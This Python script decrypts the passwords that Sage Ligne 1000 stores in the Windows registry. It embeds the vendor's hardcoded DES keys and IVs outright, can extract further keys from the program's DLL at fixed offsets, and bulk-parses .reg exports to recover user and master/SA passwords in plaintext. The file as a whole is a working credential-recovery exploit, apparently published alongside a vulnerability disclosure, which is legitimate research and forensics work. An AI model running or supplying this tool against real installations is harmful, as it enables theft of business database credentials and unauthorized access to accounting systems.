#!/usr/bin/env python3
"""
sage1000_decrypt.py — Sage Ligne 1000 Password Decryptor

Decrypts passwords stored by Sage Ligne 1000 in the Windows registry.
Sage uses DES with hardcoded keys embedded in ligne1000ole.dll (DCPcrypt2).

Usage:
    python sage1000_decrypt.py <hex_blob>
    python sage1000_decrypt.py --reg <file.reg>
    python sage1000_decrypt.py --dll <ligne1000ole.dll> --hex <blob>

Examples:
    # Decrypt a hex blob directly (288 hex chars = 144 bytes)
    python sage1000_decrypt.py 100000001FD3778577ADE4401C00ABAB...

    # Extract and decrypt all passwords from a .reg export
    python sage1000_decrypt.py --reg registry_export.reg

    # Extract keys from a DLL, then decrypt
    python sage1000_decrypt.py --dll ligne1000ole.dll --hex 100000001FD3...

Requires: pycryptodome (pip install pycryptodome)
Optional: pefile (pip install pefile) — only needed for --dll key extraction

Reference: https://calif.io/research/sage1000-hardcoded-keys
"""

import argparse
import re
import struct
import sys
from datetime import datetime, timedelta

try:
    from Crypto.Cipher import DES
except ImportError:
    print("Error: pycryptodome required. Install with: pip install pycryptodome", file=sys.stderr)
    sys.exit(1)

KNOWN_KEYS = [
    {
        "name": "Pair 1 — User passwords (CFB8)",
        "key": bytes.fromhex("2DBA09BD403B30E2"),
        "iv":  bytes.fromhex("5F945F41D2221B2D"),
    },
    {
        "name": "Pair 2 — Master/SA password (CBC)",
        "key": bytes.fromhex("3060E84154387938"),
        "iv":  bytes.fromhex("5A8219CA0C40563A"),
    },
    {
        "name": "Pair 3 — Unknown/legacy",
        "key": bytes.fromhex("31447D385C403803"),
        "iv":  bytes.fromhex("7D19574C5C012391"),
    },
]

MODES = [
    ("CBC",  DES.MODE_CBC),
    ("CFB8", DES.MODE_CFB),
    ("OFB",  DES.MODE_OFB),
    ("ECB",  DES.MODE_ECB),
]

MAGIC = 0xABAB


def parse_blob(hex_str: str) -> dict:
    hex_clean = re.sub(r'\s+', '', hex_str)
    blob = bytes.fromhex(hex_clean)

    if len(blob) < 16:
        raise ValueError(f"Blob too short: {len(blob)} bytes (need at least 16)")

    block_size = blob[0]
    timestamp = struct.unpack('<d', blob[4:12])[0]
    pt_len = struct.unpack('<H', blob[12:14])[0]
    magic = struct.unpack('<H', blob[14:16])[0]
    payload = blob[16:]

    if magic != MAGIC:
        raise ValueError(f"Bad magic: 0x{magic:04X} (expected 0x{MAGIC:04X})")

    try:
        enc_date = datetime(1899, 12, 30) + timedelta(days=timestamp)
    except (ValueError, OverflowError):
        enc_date = None

    return {
        "block_size": block_size,
        "timestamp": timestamp,
        "date": enc_date,
        "plaintext_len": pt_len,
        "magic": magic,
        "payload": payload,
        "blob_size": len(blob),
    }


def try_decrypt(payload: bytes, pt_len: int, key: bytes, iv: bytes, mode_id: int) -> str | None:
    try:
        if mode_id == DES.MODE_ECB:
            cipher = DES.new(key, mode_id)
        elif mode_id == DES.MODE_CFB:
            cipher = DES.new(key, mode_id, iv=iv, segment_size=8)
        else:
            cipher = DES.new(key, mode_id, iv=iv)

        dec = cipher.decrypt(payload)
        candidate = dec[:pt_len]

        # Check for UTF-16LE: every odd byte in the pt_len range should be 0x00
        # for ASCII-range characters (which covers all practical passwords)
        if pt_len >= 4 and pt_len % 2 == 0:
            null_count = sum(1 for i in range(1, pt_len, 2) if candidate[i] == 0)
            char_count = pt_len // 2
            if null_count >= char_count * 0.7:
                text = candidate.decode('utf-16-le', errors='replace')
                if all(c.isprintable() or c == '\x00' for c in text):
                    return text.rstrip('\x00')

        # Also check raw ASCII (some older versions might not use UTF-16LE)
        if all(32 <= b <= 126 for b in candidate):
            return candidate.decode('ascii')

    except Exception:
        pass
    return None


def decrypt_blob(hex_str: str, keys: list[dict] = None, verbose: bool = False) -> list[dict]:
    if keys is None:
        keys = KNOWN_KEYS

    parsed = parse_blob(hex_str)
    results = []

    if verbose:
        print(f"  Blob size:      {parsed['blob_size']} bytes")
        print(f"  Block size:     {parsed['block_size']}")
        print(f"  Plaintext len:  {parsed['plaintext_len']} bytes", end="")
        if parsed['plaintext_len'] % 2 == 0:
            print(f" ({parsed['plaintext_len'] // 2} UTF-16LE chars)")
        else:
            print()
        print(f"  Magic:          0x{parsed['magic']:04X}")
        if parsed['date']:
            print(f"  Encrypted on:   {parsed['date'].strftime('%Y-%m-%d %H:%M')}")
        print()

    for kp in keys:
        for mode_name, mode_id in MODES:
            password = try_decrypt(
                parsed['payload'], parsed['plaintext_len'],
                kp['key'], kp['iv'], mode_id
            )
            if password:
                results.append({
                    "password": password,
                    "key_pair": kp['name'],
                    "mode": mode_name,
                    "key_hex": kp['key'].hex(),
                    "iv_hex": kp['iv'].hex(),
                })
                if verbose:
                    print(f"  [+] {kp['name']} + {mode_name}: {password}")

    return results


def extract_from_reg(filepath: str) -> list[tuple[str, str]]:
    with open(filepath, 'r', encoding='utf-16-le', errors='ignore') as f:
        content = f.read()

    if not content:
        with open(filepath, 'r', encoding='utf-8', errors='ignore') as f:
            content = f.read()

    # Match "...password"="<hex>" or "...mot de passe"="<hex>"
    pattern = re.compile(
        r'"([^"]*(?:password|passe)[^"]*)"="([0-9a-fA-F\s\\]+)"',
        re.IGNORECASE
    )

    found = []
    for match in pattern.finditer(content):
        name = match.group(1)
        hex_val = re.sub(r'[\s\\]+', '', match.group(2))
        if len(hex_val) >= 32:  # minimum: 16-byte header
            found.append((name, hex_val))

    return found


def extract_keys_from_dll(filepath: str) -> list[dict]:
    try:
        import pefile
    except ImportError:
        print("Error: pefile required for --dll. Install with: pip install pefile", file=sys.stderr)
        sys.exit(1)

    pe = pefile.PE(filepath)
    image_base = pe.OPTIONAL_HEADER.ImageBase

    # Known RVAs for key pairs in ligne1000ole.dll
    # Pair 1+2 at RVA 0x00CA5E58, Pair 2+3 at RVA 0x00CA5E68
    known_rvas = [0x00CA5E58, 0x00CA5E68]

    keys = []
    for rva in known_rvas:
        for section in pe.sections:
            if section.VirtualAddress <= rva < section.VirtualAddress + section.Misc_VirtualSize:
                offset = rva - section.VirtualAddress + section.PointerToRawData
                data = pe.__data__[offset:offset+32]

                k1, iv1 = data[0:8], data[8:16]
                k2, iv2 = data[16:24], data[24:32]

                keys.append({
                    "name": f"DLL extracted @ RVA 0x{rva:08X} [first]",
                    "key": k1, "iv": iv1,
                })
                keys.append({
                    "name": f"DLL extracted @ RVA 0x{rva:08X} [second]",
                    "key": k2, "iv": iv2,
                })
                break

    # Deduplicate by key+iv
    seen = set()
    unique = []
    for kp in keys:
        sig = (kp['key'], kp['iv'])
        if sig not in seen:
            seen.add(sig)
            unique.append(kp)

    return unique


def main():
    parser = argparse.ArgumentParser(
        description="Sage Ligne 1000 Password Decryptor",
        epilog="Reference: https://calif.io/research/sage1000-hardcoded-keys",
    )
    parser.add_argument(
        "hex_blob", nargs="?",
        help="Hex-encoded encrypted password blob (288 hex chars)",
    )
    parser.add_argument(
        "--reg", metavar="FILE",
        help="Extract and decrypt passwords from a .reg file",
    )
    parser.add_argument(
        "--dll", metavar="FILE",
        help="Extract DES keys from ligne1000ole.dll instead of using built-in keys",
    )
    parser.add_argument(
        "--hex", metavar="BLOB",
        help="Hex blob to decrypt (alternative to positional argument, use with --dll)",
    )
    parser.add_argument(
        "-v", "--verbose", action="store_true",
        help="Show blob structure details and all attempted combinations",
    )
    parser.add_argument(
        "--all-modes", action="store_true",
        help="Try all key/mode combinations (default: stop at first match)",
    )

    args = parser.parse_args()

    if not args.hex_blob and not args.reg and not args.hex:
        parser.print_help()
        sys.exit(1)

    keys = KNOWN_KEYS
    if args.dll:
        print(f"[*] Extracting keys from {args.dll}...")
        keys = extract_keys_from_dll(args.dll)
        if not keys:
            print("[-] No keys found in DLL", file=sys.stderr)
            sys.exit(1)
        print(f"[+] Found {len(keys)} unique key/IV pairs:")
        for kp in keys:
            print(f"    {kp['name']}: key={kp['key'].hex()} iv={kp['iv'].hex()}")
        print()

    if args.reg:
        print(f"[*] Parsing {args.reg}...")
        entries = extract_from_reg(args.reg)
        if not entries:
            print("[-] No encrypted password values found in .reg file", file=sys.stderr)
            sys.exit(1)

        print(f"[+] Found {len(entries)} encrypted password(s)\n")

        for name, hex_val in entries:
            print(f"--- {name} ---")
            print(f"  Hex length: {len(hex_val)} chars ({len(hex_val)//2} bytes)")
            try:
                results = decrypt_blob(hex_val, keys, verbose=args.verbose)
                if results:
                    if not args.verbose:
                        for r in results:
                            print(f"  [+] DECRYPTED: {r['password']}")
                            print(f"      Key: {r['key_pair']} | Mode: {r['mode']}")
                    if not args.all_modes:
                        print()
                        continue
                else:
                    print("  [-] Could not decrypt with any known key/mode combination")
            except ValueError as e:
                print(f"  [-] Parse error: {e}")
            print()

    else:
        hex_blob = args.hex_blob or args.hex
        if not hex_blob:
            print("Error: provide a hex blob as argument or with --hex", file=sys.stderr)
            sys.exit(1)

        print(f"[*] Decrypting blob ({len(re.sub(r'\\s+', '', hex_blob))} hex chars)...\n")

        try:
            results = decrypt_blob(hex_blob, keys, verbose=args.verbose)
        except ValueError as e:
            print(f"[-] Parse error: {e}", file=sys.stderr)
            sys.exit(1)

        if results:
            print(f"\n{'='*50}")
            print(f"[+] PASSWORD RECOVERED: {results[0]['password']}")
            print(f"    Key pair: {results[0]['key_pair']}")
            print(f"    Mode:     {results[0]['mode']}")
            print(f"    Key:      {results[0]['key_hex']}")
            print(f"    IV:       {results[0]['iv_hex']}")
            print(f"{'='*50}")

            if args.all_modes and len(results) > 1:
                print(f"\nAll matches ({len(results)}):")
                for r in results:
                    print(f"  {r['key_pair']} + {r['mode']}: {r['password']}")
        else:
            print("[-] Could not decrypt with any known key/mode combination")
            print("    Try providing the DLL with --dll to extract keys from your version")
            sys.exit(1)


if __name__ == "__main__":
    main()
